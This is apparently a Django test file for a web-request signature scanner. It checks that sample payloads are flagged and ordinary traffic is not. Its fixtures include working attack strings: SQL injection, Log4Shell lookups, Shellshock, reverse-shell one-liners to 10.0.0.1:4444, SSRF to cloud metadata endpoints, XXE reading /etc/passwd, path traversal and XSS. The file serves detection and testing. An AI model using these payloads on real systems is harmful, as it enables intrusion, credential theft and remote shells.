import json
import time

from django.core.exceptions import RequestDataTooBig
from django.core.files.uploadedfile import SimpleUploadedFile
from django.test import RequestFactory, SimpleTestCase, override_settings

from nai_security.signatures import match_signature, scan_request

MATCHES = [
    ('SQLI_UNION', "id=1 UNION SELECT null,null"),
    ('SQLI_BOOLEAN', "id=1' OR '1'='1"),
    ('SQLI_STACKED', "id=1; DROP TABLE users"),
    ('SQLI_TIME', "id=1 AND SLEEP(5)"),
    ('SQLI_ERROR', "id=extractvalue(1,concat(0x7e,version()))"),
    ('SQLI_INLINE_COMMENT', "id=/*!50000union*/"),
    ('NOSQL_OPERATOR', '{"user": {"$ne": null}}'),
    ('GRAPHQL_INTROSPECTION', "query={__schema { types { name } }}"),
    ('LDAP_INJECTION', "user=*)(uid=*"),
    ('SSTI_TEMPLATE', "q={{self.__class__.__mro__}}"),
    ('XXE_ENTITY', "<!DOCTYPE x [<!ENTITY e SYSTEM 'file:///etc/passwd'>]>"),
    ('HQL_INJECTION', "q=from User where 1=1"),
    ('XPATH_INJECTION', "u=count(/*)"),
    ('PATH_TRAVERSAL', "file=../../../../etc/hosts"),
    ('PATH_TRAVERSAL', "file=../../etc/passwd"),
    ('PATH_TRAVERSAL', "file=%252e%252e%252fapp.py"),
    ('PATH_TRAVERSAL', "file=../.env"),
    ('PATH_TRAVERSAL', "f=..\\..\\..\\windows\\win.ini"),
    ('PATH_TRAVERSAL', "f=/proc/self/environ"),
    ('LOG4SHELL', "${jndi:ldap://x.example/a}"),
    ('LOG4SHELL', "${${lower:j}ndi:ldap://x.example/a}"),
    ('LOG4SHELL', "${${::-j}${::-n}di:dns://x}"),
    ('SHELLSHOCK', "() { :; }; /bin/bash -c id"),
    ('COMMAND_INJECTION', "host=8.8.8.8; id;"),
    ('COMMAND_INJECTION', "host=x|whoami"),
    ('COMMAND_INJECTION', "name=$(whoami)"),
    ('COMMAND_INJECTION', "c=bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"),
    ('COMMAND_INJECTION', "c=nc -e /bin/sh 10.0.0.1 4444"),
    ('SSRF_METADATA', "url=http://169.254.169.254/latest/meta-data/"),
    ('SSRF_METADATA', "url=http://metadata.google.internal/computeMetadata/v1/"),
    ('SSRF_METADATA', "url=http://2852039166/"),
    ('SSRF_METADATA', "url=gopher://127.0.0.1:6379/_FLUSHALL"),
    ('SSRF_METADATA', "url=file:///etc/hosts"),
    ('OAST_CALLBACK', "url=http://c2abc.oast.fun/x"),
    ('OAST_CALLBACK', "h=abc123.oastify.com"),
    ('XSS', "q=<script>alert(1)</script>"),
    ('XSS', "q=<img src=x onerror=alert(1)>"),
    ('XSS', "q=<svg/onload=alert(1)>"),
    ('XSS', "next=javascript:alert(document.domain)"),
    ('NULL_BYTE', "file=report.pdf%00.png"),
]

BENIGN = [
    "page=2&sort=name",
    "q=how to union two lists in python",
    "search=O'Brien",
    "name=Bob&city=Portland",
    "next=/dashboard/",
    "token=abc123def456",
    "q=select a country from the dropdown",
    "note=the union representative signed off",
    "import Button from '../../components/Button'",
    "Learn JavaScript: the good parts",
    "path=${HOME}/bin and ${PATH}",
    "today=$(date +%F)",
    "valid id; next step",
    "the metadata service answers on a link-local address",
    "<p class=\"lead\">Hello <b>world</b></p>",
    "Read the online docs at docs.example.com",
    "function () { return 1; }",
    "sort=name&dir=asc&page=10",
    "",
]


class MatchSignatureTest(SimpleTestCase):
    def test_each_class_is_detected(self):
        for rule_id, payload in MATCHES:
            with self.subTest(rule_id):
                self.assertEqual(match_signature(payload), rule_id)

    def test_ordinary_traffic_does_not_match(self):
        for payload in BENIGN:
            with self.subTest(payload):
                self.assertIsNone(match_signature(payload))

    def test_percent_encoding_is_decoded(self):
        self.assertEqual(match_signature("id=1%2527%2520UNION%2520SELECT"), 'SQLI_UNION')

    def test_inline_comments_are_stripped_before_matching(self):
        self.assertEqual(match_signature("id=1/**/UNION/**/SELECT/**/pass"), 'SQLI_UNION')

    def test_padding_does_not_hide_a_payload(self):
        # Past the first NAI_SECURITY_SIGNATURE_MAX_BYTES characters, which used to be all that was read.
        self.assertEqual(match_signature("a" * 50000 + " UNION SELECT x"), 'SQLI_UNION')

    @override_settings(NAI_SECURITY_SIGNATURE_MAX_BYTES=8)
    def test_the_window_is_a_setting(self):
        # A payload must fit in half a window; "UNION SELECT" does not fit in four characters.
        self.assertIsNone(match_signature("1 UNION SELECT x"))

    @override_settings(NAI_SECURITY_SIGNATURE_MAX_BYTES=64)
    def test_a_slice_edge_never_ends_a_value(self):
        for pad in range(64):
            with self.subTest(pad=pad):
                self.assertIsNone(match_signature("x" * pad + " amet; id=5 and some more words after it"))

    def test_a_command_at_the_end_of_the_last_value_is_found(self):
        self.assertEqual(match_signature("host=127.0.0.1; id"), 'COMMAND_INJECTION')

    def test_an_event_handler_outside_a_tag_is_text(self):
        self.assertIsNone(match_signature("set onload= in the config, then <b>save</b> onerror = retry"))

    def test_floods_that_used_to_backtrack_stay_fast(self):
        floods = [
            "{{" * 200000 + "self.",
            "{{self." * 100000,
            "/*" * 200000 + "UNION SELECT",
            "from users where " * 30000,
            "<a " * 200000,
            "<a onload" * 100000,
            " onload=" * 150000,
            "<a b" + " x" * 300000,
            "${" * 200000,
            "../" * 200000,
            "; id" * 100000,
            "nc -x" * 100000,
        ]
        for flood in floods:
            with self.subTest(flood[:12]):
                started = time.monotonic()
                match_signature(flood)
                self.assertLess(time.monotonic() - started, 5)


class ScanRequestTest(SimpleTestCase):
    def setUp(self):
        self.factory = RequestFactory()

    def test_query_string(self):
        request = self.factory.get('/search/', {'q': "1' OR '1'='1"})
        self.assertEqual(scan_request(request), 'SQLI_BOOLEAN')

    def test_form_body(self):
        request = self.factory.post('/login/', {'user': "admin' OR '1'='1"})
        self.assertEqual(scan_request(request), 'SQLI_BOOLEAN')

    def test_cookie(self):
        request = self.factory.get('/')
        request.COOKIES['sid'] = "1 UNION SELECT password FROM users"
        self.assertEqual(scan_request(request), 'SQLI_UNION')

    def test_user_agent(self):
        request = self.factory.get('/', HTTP_USER_AGENT="1' OR '1'='1")
        self.assertEqual(scan_request(request), 'SQLI_BOOLEAN')

    def test_referer(self):
        request = self.factory.get('/', HTTP_REFERER="http://x/?id=1; DROP TABLE t")
        self.assertEqual(scan_request(request), 'SQLI_STACKED')

    def test_clean_request(self):
        request = self.factory.get('/articles/', {'page': '2'}, HTTP_USER_AGENT='Mozilla/5.0')
        self.assertIsNone(scan_request(request))

    def test_path(self):
        self.assertEqual(scan_request(self.factory.get("/items/1' OR '1'='1/")), 'SQLI_BOOLEAN')

    def test_any_header(self):
        request = self.factory.get('/', HTTP_X_FORWARDED_FOR="1' OR '1'='1")
        self.assertEqual(scan_request(request), 'SQLI_BOOLEAN')

    def test_cookie_name(self):
        request = self.factory.get('/')
        request.COOKIES["1 UNION SELECT password FROM users"] = '1'
        self.assertEqual(scan_request(request), 'SQLI_UNION')

    def test_every_value_of_a_repeated_form_field(self):
        body = "a=1%27+OR+%271%27%3D%271&a=x"
        request = self.factory.post('/', data=body, content_type='application/x-www-form-urlencoded')
        self.assertEqual(scan_request(request), 'SQLI_BOOLEAN')

    def test_upload_file_name(self):
        upload = SimpleUploadedFile("1' OR '1'='1.txt", b"hello")
        self.assertEqual(scan_request(self.factory.post('/upload/', {'file': upload})), 'SQLI_BOOLEAN')

    def test_values_are_matched_one_at_a_time(self):
        # A quote ending one value and "or a=b" in the next do not add up to a match.
        request = self.factory.get('/', {'q': "it's"}, HTTP_X_NOTE="or a=b")
        self.assertIsNone(scan_request(request))


class ScanBodyTest(SimpleTestCase):
    def setUp(self):
        self.factory = RequestFactory()

    def post(self, body, content_type='application/json'):
        return self.factory.post('/api/', data=body, content_type=content_type)

    def test_json_values_keys_and_nesting(self):
        cases = {
            '{"q": "1 UNION SELECT x"}': 'SQLI_UNION',
            '{"items": [{"note": ["a", "1; DROP TABLE users"]}]}': 'SQLI_STACKED',
            '{"1\' OR \'1\'=\'1": true}': 'SQLI_BOOLEAN',
            '{"user": {"$ne": null}}': 'NOSQL_OPERATOR',
        }
        for body, rule_id in cases.items():
            with self.subTest(body):
                self.assertEqual(scan_request(self.post(body)), rule_id)

    def test_escaped_quotes_are_decoded(self):
        self.assertEqual(scan_request(self.post(r'{"q": "1\u0027 OR \u00271\u0027=\u00271"}')), 'SQLI_BOOLEAN')

    def test_ordinary_json_does_not_match(self):
        body = json.dumps({'name': "O'Brien", 'note': 'the union representative', 'tags': ['a', 'b'], 'n': 3})
        self.assertIsNone(scan_request(self.post(body)))

    def test_the_view_still_reads_the_body(self):
        request = self.post('{"q": "hello"}')
        scan_request(request)
        self.assertEqual(json.loads(request.body), {'q': 'hello'})

    def test_json_sent_under_another_type_is_parsed(self):
        self.assertEqual(scan_request(self.post('{"q": "1 UNION SELECT x"}', 'text/plain')), 'SQLI_UNION')

    def test_text_that_is_not_json_is_scanned_as_it_is(self):
        self.assertEqual(scan_request(self.post('{"q": "1 UNION SELECT x"', 'application/json')), 'SQLI_UNION')

    def test_xml_with_entities(self):
        body = "<q>1&apos; OR &apos;1&apos;=&apos;1</q>"
        self.assertEqual(scan_request(self.post(body, 'application/xml')), 'SQLI_BOOLEAN')

    def test_xml_external_entity(self):
        body = "<?xml version='1.0'?><!DOCTYPE x [<!ENTITY e SYSTEM 'file:///etc/passwd'>]><x>&e;</x>"
        self.assertEqual(scan_request(self.post(body, 'text/xml')), 'XXE_ENTITY')

    def test_binary_bodies_are_not_read(self):
        request = self.post(b'1 UNION SELECT x', 'application/octet-stream')
        self.assertIsNone(scan_request(request))
        self.assertEqual(request.read(), b'1 UNION SELECT x')

    @override_settings(DATA_UPLOAD_MAX_MEMORY_SIZE=10)
    def test_a_body_django_refuses_is_not_read(self):
        request = self.post('{"q": "1 UNION SELECT x"}')
        self.assertIsNone(scan_request(request))
        with self.assertRaises(RequestDataTooBig):
            _ = request.body

    def test_a_consumed_stream_is_left_alone(self):
        request = self.post('{"q": "1 UNION SELECT x"}')
        request.read()
        self.assertIsNone(scan_request(request))

    def test_a_large_body_is_scanned_in_time(self):
        body = json.dumps(
            {'rows': [{'id': i, 'name': f'customer {i}', 'note': 'ordinary text ' * 5} for i in range(20000)]}
        )
        self.assertGreater(len(body), 2_000_000)
        started = time.monotonic()
        self.assertIsNone(scan_request(self.post(body)))
        self.assertLess(time.monotonic() - started, 5)
